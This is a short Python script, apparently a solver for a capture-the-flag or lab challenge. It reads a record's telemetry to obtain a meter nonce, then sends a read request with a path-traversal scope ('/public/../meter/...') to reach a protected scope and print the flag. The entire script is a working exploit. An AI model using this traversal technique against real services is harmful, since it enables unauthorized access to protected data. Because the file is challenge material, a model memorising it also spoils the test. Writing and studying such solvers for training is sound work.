#!/usr/bin/env python3
"""Gen 4: public virtual scope traverses into a protected meter scope."""
import json
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    request = urllib.request.Request(base.rstrip("/") + path, data=data,
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = int(api(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"])
    scope = f"/public/../meter/{nonce}/records"
    return api(base, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"scope": scope},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
